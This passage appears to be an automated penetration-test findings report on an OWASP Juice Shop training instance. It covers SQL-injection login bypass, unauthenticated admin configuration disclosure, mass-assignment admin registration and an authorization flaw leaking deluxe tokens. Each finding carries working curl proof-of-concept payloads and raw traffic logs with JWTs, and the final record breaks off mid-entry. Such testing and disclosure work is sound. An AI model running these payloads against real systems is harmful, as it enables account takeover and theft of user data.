The login endpoint concatenates the `email` value into the user lookup query, so an arbitrary password plus a tautology in email authenticates the caller. A generic payload returns the session of the first record (the admin user, id 1, role admin); a targeted payload logs in as any chosen account.

Requests:
1) POST /rest/user/login  {"email":"' OR 1=1--","password":"whatever"} -> HTTP 200, authentication.token decodes to {"data":{"id":1,"email":"admin@juice-sh.op","role":"admin",...},"bid":1}
2) Same token used on GET /api/Users/ -> HTTP 200, 24 user records (unauthenticated -> 401)
3) POST /rest/user/login {"email":"' OR email='ciso@juice-sh.op'--","password":"x"} -> HTTP 200, umail "ciso@juice-sh.op" (deluxe account)

The returned JWT also places the user's unsalted MD5 password hash inside the token payload, aiding credential reuse/cracking.

**PoC:**

```
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"'"'"' OR 1=1--","password":"whatever"}'
# => 200 {"authentication":{"token":"<JWT with data.id=1, role=admin>","bid":1,"umail":"admin@juice-sh.op"}}

curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"'"'"' OR email='"'"'ciso@juice-sh.op'"'"'--","password":"x"}'
# => 200 login as ciso@juice-sh.op without knowing its password

TOKEN=$(...); curl -s http://juice:3000/api/Users/ -H "Authorization: Bearer $TOKEN"
# => 200, 24 users (no token => 401)
```

**Explicitly bound evidence (declared order):**
- Binding #76: proof, activity #3886
curl login with email payload ' OR 1=1-- returns admin JWT; /api/Users/ with that token returns 24 rows; targeted ' OR email='ciso@juice-sh.op'-- logs in as ciso

```text
{
  "id": 3886,
  "kind": "tool_use",
  "detail": "injected token len: 717\napiUsers_with_injected_token=200\nrows returned: 24\n--- targeted: login as ciso via injection ---\n200\nlogged in as: ciso@juice-sh.op\neyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJ\n",
  "worker": "worker",
  "node_id": 670,
  "summary": "$ cd work670 && INJ=$(curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{\"email\":\"'\"'\"' OR 1=1--\",\"password\":\"x\"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)[\"authentication\"][\"token\"])') && echo \"$INJ\" > sqli.jwt && echo \"injected token len: ${#INJ}\" && curl -s \"http://juice:3000/api/Users/\" -H \"Authorization: Bearer $INJ\" -o inj_users.json -w 'apiUsers_with_injected_token=%{http_code}\\n' && python3 -c \"import json;d=json.load(open('inj_user",
  "created_at": "2026-11-09 02:30:12.951388+00:00"
}
```


### #690 — Unauthenticated access to /rest/admin/application-configuration and /rest/admin/application-version leaks server config and per-user security answers

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test broken access control and IDOR at http://juice:3000 by enumerating basket and order IDs (/rest/basket/{id}, /api/Baskets, /api/Orders), user objects (/api/Users/{id}, /rest/user/whoami), and admin-only endpoints with and without authentication to confirm unauthorized access to other users' data or privileged functionality.

The /rest/admin/* namespace is registered ahead of the authorization middleware, so administrative information endpoints answer anonymous requests with HTTP 200.

- GET /rest/admin/application-version (no Authorization header) -> 200 {"version":"20.3.0"} (exact product version).
- GET /rest/admin/application-configuration (no Authorization header) -> 200, 36 KB of server configuration, including:
  * application.googleOauth.clientId = 1005568560502-6hm16lef8oh46r2d98vf2ohlnj4nfhq.apps.googleusercontent.com plus the full authorizedRedirects allow-list (demo/heroku/preview/staging/localhost proxies),
  * application.domain, server.basePath/baseUrl, chatbot model config, securityTxt contacts/encryption key URL,
  * CTF/challenge internals and file hints (e.g. fileForRetrieveBlueprintChallenge, keywordsForPastebinDataLeakChallenge, overwriteUrlForProductTamperingChallenge, csafHashValue),
  * previously private security-question answers for specific users: memories entries with "geoStalkingMetaSecurityQuestion":14 / "geoStalkingMetaSecurityAnswer":"Daniel Boone National Forest" and "geoStalkingVisualSecurityQuestion":10 / "geoStalkingVisualSecurityAnswer":"ITsec" — the very secrets the password-reset/account-recovery flow relies on.

Impact: unauthenticated disclosure of version banner (facilitates CVE targeting), OAuth client/redirect trust configuration, internal business/challenge metadata and per-user account-recovery secrets, all behind an "admin" URL that any visitor can fetch.

**PoC:**

```
curl -s http://juice:3000/rest/admin/application-version
# {"version":"20.3.0"}

curl -s http://juice:3000/rest/admin/application-configuration | head -c 300
# {"config":{"server":{"port":3000,"basePath":"","baseUrl":"http://localhost:3000"},"application":{"domain":"juice-sh.op",...}}}

curl -s http://juice:3000/rest/admin/application-configuration | \
  python3 -c 'import json,sys;c=json.load(sys.stdin)["config"];print(c["application"]["googleOauth"]["clientId"]);print([m for m in c["memories"] if "SecurityAnswer" in str(m)])'
# 1005568560502-6hm16lef8oh46r2d98vf2ohlnj4nfhq.apps.googleusercontent.com
# [{'image': 'favorite-hiking-place.png', ..., 'geoStalkingMetaSecurityAnswer': 'Daniel Boone National Forest'}, {'image': 'IMG_4253.jpg', ..., 'geoStalkingVisualSecurityAnswer': 'ITsec'}]
```

**Explicitly bound evidence (declared order):**
- Binding #75: proof, traffic #17301
Anonymous GET /rest/admin/application-configuration (no Authorization header) -> 200 full config incl googleOauth clientId and geoStalking security answers

```text
{
  "id": 17301,
  "url": "http://juice:3000/rest/admin/application-configuration",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/rest/admin/application-configuration",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"config\":{\"server\":{\"port\":3000,\"basePath\":\"\",\"baseUrl\":\"http://localhost:3000\"},\"application\":{\"domain\":\"juice-sh.op\",\"name\":\"OWASP Juice Shop\",\"logo\":\"JuiceShop_Logo.png\",\"favicon\":\"favicon_js.ico\",\"theme\":\"bluegrey-lightgreen\",\"showVersionNumber\":true,\"showGitHubLinks\":true,\"localBackupEnabled\":true,\"numberOfRandomFakeUsers\":0,\"altcoinName\":\"Juicycoin\",\"privacyContactEmail\":\"donotreply@owasp-juice.shop\",\"customMetricsPrefix\":\"juiceshop\",\"chatBot\":{\"name\":\"Juicy the Smart Assistant\",\"avatar\":\"JuicyChatBot.png\",\"model\":\"gemma4:e4b\",\"llmMaxRetries\":2,\"sampleQuestions\":[\"CHATBOT_PROMPT_RECOMMENDATION_SUMMER_PARTY\",\"CHATBOT_PROMPT_RECOMMENDATION_POPULAR\",\"CHATBOT_PROMPT_RECOMMENDATION_SUGAR_FREE\",\"CHATBOT_PROMPT_RECOMMENDATION_START_DAY\",\"CHATBOT_PROMPT_RECOMMENDATION_SEASONAL\"]},\"social\":{\"blueSkyUrl\":\"https://bsky.app/profile/owasp-juice.shop\",\"mastodonUrl\":\"https://fosstodon.org/@owasp_juiceshop\",\"twitterUrl\":\"https://twitter.com/owasp_juiceshop\",\"facebookUrl\":\"https://www.facebook.com/owasp.juiceshop\",\"slackUrl\":\"https://owasp.org/slack/invite\",\"redditUrl\":\"https://www.reddit.com/r/owasp_juiceshop\",\"pressKitUrl\":\"https://github.com/OWASP/owasp-swag/tree/master/projects/juice-shop\",\"nftUrl\":\"https://opensea.io/collection/juice-shop\",\"questionnaireUrl\":null},\"recyclePage\":{\"topProductImage\":\"fruit_press.jpg\",\"bottomProductImage\":\"apple_pressings.jpg\"},\"welcomeBanner\":{\"showOnFirstStart\":true,\"title\":\"Welcome to OWASP Juice Shop!\",\"message\":\"<p>Being a web application with a vast number of intended security vulnerabilities, the <strong>OWASP Juice Shop</strong> is supposed to be the opposite of a best practice or template application for web developers: It is an awareness, training, demonstration and exercise tool for security risks in modern web applications. The <strong>OWASP Juice Shop</strong> is an open-source project hosted by the non-profit <a href='https://owasp.org' target='_blank'>Open Worldwide Application Security Project (OWASP)</a> and is developed and maintained by volunteers. Check out the link below for more information and documentation on the project.</p><h1><a href='https://owasp-juice.shop' target='_blank'>https://owasp-juice.shop</a></h1>\"},\"cookieConsent\":{\"message\":\"This website uses fruit cookies to ensure you get the juiciest tracking experience.\",\"dismissText\":\"Me want it!\",\"linkText\":\"But me wait!\",\"linkUrl\":\"https://www.youtube.com/watch?v=9PnbKL3wuH4\"},\"securityTxt\":{\"contact\":\"mailto:donotreply@owasp-juice.shop\",\"encryption\":\"https://keybase.io/bkimminich/pgp_keys.asc?fingerprint=19c01cb7157e4645e9e2c863062a85a8cbfbdcda\",\"acknowledgements\":\"/#/score-board\",\"hiring\":\"/#/jobs\",\"csaf\":\"/.well-known/csaf/provider-metadata.json\"},\"promotion\":{\"video\":\"owasp_promo.mp4\",\"subtitles\":\"owasp_promo.vtt\"},\"easterEggPlanet\":{\"name\":\"Orangeuze\",\"overlayMap\":\"orangemap2k.avif\"},\"googleOauth\":{\"clientId\":\"1005568560502-6hm16lef8oh46hr2d98vf2ohlnj4nfhq.apps.googleusercontent.com\",\"authorizedRedirects\":[{\"uri\":\"https://demo.owasp-juice.shop\"},{\"uri\":\"https://juice-shop.herokuapp.com\"},{\"uri\":\"https://preview.owasp-juice.shop\"},{\"uri\":\"https://juice-shop-staging.herokuapp.com\"},{\"uri\":\"https://juice-shop.wtf\"},{\"uri\":\"http://localhost:3000\",\"proxy\":\"https://local3000.owasp-juice.shop\"},{\"uri\":\"http://127.0.0.1:3000\",\"proxy\":\"https://local3000.owasp-juice.shop\"},{\"uri\":\"http://localhost:4200\",\"proxy\":\"https://local4200.owasp-juice.shop\"},{\"uri\":\"http://127.0.0.1:4200\",\"proxy\":\"https://local4200.owasp-juice.shop\"},{\"uri\":\"http://192.168.99.100:3000\",\"proxy\":\"https://localmac.owasp-juice.shop\"},{\"uri\":\"http://192.168.99.100:4200\",\"proxy\":\"https://localmac.owasp-juice.shop\"},{\"uri\":\"http://penguin.termina.linux.test:3000\",\"proxy\":\"https://localchromeos.owasp-juice.shop\"},{\"uri\":\"http://penguin.termina.linux.test:4200\",\"proxy\":\"https://localchromeos.owasp-juice.shop\"}]}},\"challenges\":{\"showSolvedNotifications\":true,\"showHints\":true,\"showMitigations\":true,\"codingChallengesEnabled\":\"solved\",\"restrictToTutorialsFirst\":false,\"overwriteUrlForProductTamperingChallenge\":\"https://owasp.slack.com\",\"overwriteUrlForCsrfChallenge\":\"http://htmledit.squarefree.com\",\"xssBonusPayload\":\"<iframe width=\\\"100%\\\" height=\\\"166\\\" scrolling=\\\"no\\\" frameborder=\\\"no\\\" allow=\\\"autoplay\\\" src=\\\"https://w.soundcloud.com/player/?url=https%3A//api.soundcloud.com/tracks/771984076&color=%23ff5500&auto_play=true&hide_related=false&show_comments=true&show_user=true&show_reposts=false&show_teaser=true\\\"></iframe>\",\"safetyMode\":\"auto\",\"csafHashValue\":\"7e7ce7c65db3bf0625fcea4573d25cff41f2f7e3474f2c74334b14fc65bb4fd26af802ad17a3a03bf0eee6827a00fb8f7905f338c31b5e6ea9cb31620242e843\",\"metricsIgnoredUserAgents\":[\"Prometheus\",\"Alloy\",\"promscrape\",\"otelcol\"]},\"hackingInstructor\":{\"isEnabled\":true,\"avatarImage\":\"JuicyBot.png\",\"hintPlaybackSpeed\":\"normal\"},\"products\":[{\"name\":\"Apple Juice (1000ml)\",\"price\":1.99,\"deluxePrice\":0.99,\"limitPerUser\":5,\"description\":\"The all-time classic.\",\"image\":\"apple_juice.jpg\",\"alternateImages\":[{\"file\":\"apple_juice-1x.avif\",\"format\":\"image/avif\",\"density\":\"1x\"},{\"file\":\"apple_juice-2x.avif\",\"format\":\"image/avif\",\"density\":\"2x\"},{\"file\":\"apple_ju
[excerpt truncated; full stored snapshot is in JSON export]
```


### #689 — Mass assignment at /api/Users registration lets an anonymous visitor create an admin account

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken access control and IDOR at http://juice:3000 by enumerating basket and order IDs (/rest/basket/{id}, /api/Baskets, /api/Orders), user objects (/api/Users/{id}, /rest/user/whoami), and admin-only endpoints with and without authentication to confirm unauthorized access to other users' data or privileged functionality.

The self-service registration endpoint copies client-supplied fields straight into the user record, including the privileged `role` attribute. Sending role:"admin" during registration creates a fully privileged admin account without any approval or authorization check.

Evidence: POST /api/Users with {"email":"idor2@test.local",...,"role":"admin"} -> HTTP 201 Created, Location: /api/Users/26, body {"status":"success","data":{...,"id":26,"email":"idor2@test.local","role":"admin","profileImage":"/assets/images/uploads/defaultAdmin.png"}}. Logging in returns a JWT whose payload decodes to {"id":26,"email":"idor2@test.local","role":"admin"}; GET /api/Users with a customer token later lists id 26 with role "admin".

Impact: any anonymous visitor can mint an administrator account, bypassing the intended customer-only registration. Note on testing limits: admin-only routes PUT /api/Users/:id and /api/SecurityAnswers returned HTTP 401 "error:1E08010C:DECODER routines::unsupported" for every token tried (customer and injected admin), so no further privileged action beyond holding the admin role/claim was demonstrated; the server nevertheless accepted and persisted the elevated role.

**PoC:**

```
# Register a normal user account but inject role=admin
curl -s -i -X POST http://juice:3000/api/Users -H 'Content-Type: application/json' \
  -d '{"email":"idor2@test.local","password":"Passw0rd!123","passwordRepeat":"Passw0rd!123","role":"admin","securityQuestion":{"id":1},"securityAnswer":"blue"}'
# HTTP/1.1 201 Created
# Location: /api/Users/26
# {"status":"success","data":{...,"id":26,"email":"idor2@test.local","role":"admin",...}}

# The issued session carries the admin role
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"idor2@test.local","password":"Passw0rd!123"}' | \
  python3 -c 'import json,sys,base64;t=json.load(sys.stdin)["authentication"]["token"];p=t.split(".")[1];p+="="*(-len(p)%4);print(json.loads(base64.urlsafe_b64decode(p))["data"]["role"])'
# admin
```

**Explicitly bound evidence (declared order):**
- Binding #73: proof, traffic #17383
POST /api/Users body contains role":"admin"; 201 Created returns id 26 with role admin

```text
{
  "id": 17383,
  "url": "http://juice:3000/api/Users",
  "method": "POST",
  "status": 201,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/Users",
    "body": "{\"email\":\"idor2@test.local\",\"password\":\"Passw0rd!123\",\"passwordRepeat\":\"Passw0rd!123\",\"role\":\"admin\",\"securityQuestion\":{\"id\":1},\"securityAnswer\":\"blue\"}",
    "method": "POST",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Content-Type": "application/json",
      "Content-Length": "153",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":{\"username\":\"\",\"deluxeToken\":\"\",\"lastLoginIp\":\"0.0.0.0\",\"profileImage\":\"/assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"id\":26,\"email\":\"idor2@test.local\",\"role\":\"admin\",\"updatedAt\":\"2026-11-09T02:30:48.595Z\",\"createdAt\":\"2026-11-09T02:30:48.595Z\",\"deletedAt\":null}}",
    "status": 201,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:48 GMT",
      "ETag": "W/\"135-eGvUu7BJcpnCzcQeNTuuigK/WgA\"",
      "Vary": "Accept-Encoding",
      "Location": "/api/Users/26",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "application/json; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Content-Length": "309",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:48.694784+00:00"
}
```

- Binding #74: verification, traffic #17435
GET /api/Users lists id 26 (idor2@test.local) with role admin after login

```text
{
  "id": 17435,
  "url": "http://juice:3000/api/Users",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/Users",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imlkb3IxQHRlc3QubG9jYWwiLCJwYXNzd29yZCI6ImRkMDA1MTBjOWM3NWE4NWQ5ZTQzZTE5MjBiMzFkOGU0Iiwicm9sZSI6ImN1c3RvbWVyIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0LnN2ZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjo2LCJpYXQiOjE3OTQxOTE0MDJ9.OgSIuwNI2Qs0VBfV2v6wo74c6YXrDIoC04gaL8U2htz1tsz_32rKmoUpY5mIJ1IclkN6DbsnxebEgkm8NMef8fxvTWDMjLRipskgWT76bcHQpK6e1oDeUyauFY4ZII50o-X9uzrHOJ4BSxIYbwcm1B03YCH1c7hgW2EvF4Z3J-M",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":[{\"id\":1,\"username\":\"\",\"email\":\"admin@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.692Z\",\"updatedAt\":\"2026-11-09T02:28:50.692Z\",\"deletedAt\":null},{\"id\":2,\"username\":\"\",\"email\":\"jim@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":3,\"username\":\"\",\"email\":\"bender@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":4,\"username\":\"bkimminich\",\"email\":\"bjoern.kimminich@gmail.com\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":5,\"username\":\"\",\"email\":\"ciso@juice-sh.op\",\"role\":\"deluxe\",\"deluxeToken\":\"d715c2c75d4a42d3825a050e0a0163c1959b51165373f17bd8eed7b1e05bf20d\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":6,\"username\":\"\",\"email\":\"support@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":7,\"username\":\"\",\"email\":\"morty@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":8,\"username\":\"\",\"email\":\"mc.safesearch@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":9,\"username\":\"\",\"email\":\"J12934@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":10,\"username\":\"wurstbrot\",\"email\":\"wurstbrot@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":11,\"username\":\"\",\"email\":\"amy@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null},{\"id\":12,\"username\":\"\",\"email\":\"bjoern@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/12.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null},{\"id\":13,\"username\":\"\",\"email\":\"bjoern@owasp.org\",\"role\":\"deluxe\",\"deluxeToken\":\"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/13.jpg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null},{\"id\":15,\"username\":\"\",\"email\":\"accountant@juice-sh.op\",\"role\":\"accounting\",\"deluxeToken\":\"\",\"lastLoginIp\":\"123.456.789\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null},{\"id\":16,\"username\":\"\",\"email\":\"uvogin@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"de
[excerpt truncated; full stored snapshot is in JSON export]
```


### #688 — /rest/user/authentication-details exposes every user's account data and live deluxe tokens to any authenticated customer

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken access control and IDOR at http://juice:3000 by enumerating basket and order IDs (/rest/basket/{id}, /api/Baskets, /api/Orders), user objects (/api/Users/{id}, /rest/user/whoami), and admin-only endpoints with and without authentication to confirm unauthorized access to other users' data or privileged functionality.

GET /rest/user/authentication-details is meant to serve the admin user-management view but only enforces "valid JWT". A normal customer (user id 25, role customer) receives the authentication details of every account:

HTTP 200 with 24 records (all users except the newly created one) containing id, username, email, role, deluxeToken, lastLoginIp, totpSecret, lastLoginTime and a masked password. Critically the deluxe membership tokens are returned in clear for every deluxe account:
- id 5 ciso@juice-sh.op role deluxe deluxeToken d715c2c75d4a42d3825a050e0a0163c1959b51165373f17bd8eed7b1e05bf20d
- id 13 bjoern@owasp.org role deluxe deluxeToken efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4
- id 20 stan@juice-sh.op role deluxe deluxeToken 8f70e0f4b05685efff1ab979e8f5d7e39850369309bb206c2ad3f7d51a1f4e39
- id 21 ethereum@juice-sh.op role deluxe deluxeToken b49b30b294d8c76f5a34fc243b9b9cccb057b3f675b07a5782276a547957f8ff
It also lists every admin account (admin@juice-sh.op, bjoern.kimminich@gmail.com, support@juice-sh.op, J12934@juice-sh.op, wurstbrot@juice-sh.op, testing@juice-sh.op, cloud-admin@juice-sh.op) and lastLoginTime values, enabling activity tracking.

Anonymous requests get 401, yet any self-registered account sees everything. Impact: sensitive account/authentication data disclosure, deluxe-token replay for premium features, and reconnaissance for credential attacks.

**PoC:**

```
TOKEN=<customer JWT, user id 25, role customer>
curl -s -o /dev/null -w '%{http_code}\n' http://juice:3000/rest/user/authentication-details
# 401
curl -s -H "Authorization: Bearer $TOKEN" http://juice:3000/rest/user/authentication-details
# -> 200 {"status":"success","data":[{"id":1,"email":"admin@juice-sh.op","password":"********","role":"admin",...,"lastLoginTime":1794191426},
#    {"id":5,"email":"ciso@juice-sh.op","role":"deluxe","deluxeToken":"d715c2c75d4a42d3825a050e0a0163c1959b51165373f17bd8eed7b1e05bf20d",...}, ...]}
```

**Explicitly bound evidence (declared order):**
- Binding #70: baseline, traffic #17353
Anonymous GET /rest/user/authentication-details -> 401 No Authorization header

```text
{
  "id": 17353,
  "url": "http://juice:3000/rest/user/authentication-details",
  "method": "GET",
  "status": 401,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/rest/user/authentication-details",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "<html>\n  <head>\n    <meta charset='utf-8'> \n    <title>UnauthorizedError: No Authorization header was found</title>\n    <style>* {\n  margin: 0;\n  padding: 0;\n  outline: 0;\n}\n\nbody {\n  padding: 80px 100px;\n  font: 13px \"Helvetica Neue\", \"Lucida Grande\", \"Arial\";\n  background: #ECE9E9 -webkit-gradient(linear, 0% 0%, 0% 100%, from(#fff), to(#ECE9E9));\n  background: #ECE9E9 -moz-linear-gradient(top, #fff, #ECE9E9);\n  background-repeat: no-repeat;\n  color: #555;\n  -webkit-font-smoothing: antialiased;\n}\nh1, h2 {\n  font-size: 22px;\n  color: #343434;\n}\nh1 em, h2 em {\n  padding: 0 5px;\n  font-weight: normal;\n}\nh1 {\n  font-size: 60px;\n}\nh2 {\n  margin-top: 10px;\n}\nul li {\n  list-style: none;\n}\n#stacktrace {\n  margin-left: 60px;\n}\n</style>\n  </head>\n  <body>\n    <div id=\"wrapper\">\n      <h1>OWASP Juice Shop (Express ^4.22.1)</h1>\n      <h2><em>401</em> UnauthorizedError: No Authorization header was found</h2>\n      <ul id=\"stacktrace\"></ul>\n    </div>\n  </body>\n</html>\n",
    "status": 401,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:37 GMT",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "text/html; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "Transfer-Encoding": "chunked",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:37.241953+00:00"
}
```

- Binding #71: proof, traffic #17329
GET with customer user25 JWT -> 200 24 records incl roles, lastLoginTime and clear-text deluxeToken values

```text
{
  "id": 17329,
  "url": "http://juice:3000/rest/user/authentication-details",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/rest/user/authentication-details",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imlkb3IxQHRlc3QubG9jYWwiLCJwYXNzd29yZCI6ImRkMDA1MTBjOWM3NWE4NWQ5ZTQzZTE5MjBiMzFkOGU0Iiwicm9sZSI6ImN1c3RvbWVyIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0LnN2ZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjo2LCJpYXQiOjE3OTQxOTE0MDJ9.OgSIuwNI2Qs0VBfV2v6wo74c6YXrDIoC04gaL8U2htz1tsz_32rKmoUpY5mIJ1IclkN6DbsnxebEgkm8NMef8fxvTWDMjLRipskgWT76bcHQpK6e1oDeUyauFY4ZII50o-X9uzrHOJ4BSxIYbwcm1B03YCH1c7hgW2EvF4Z3J-M",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
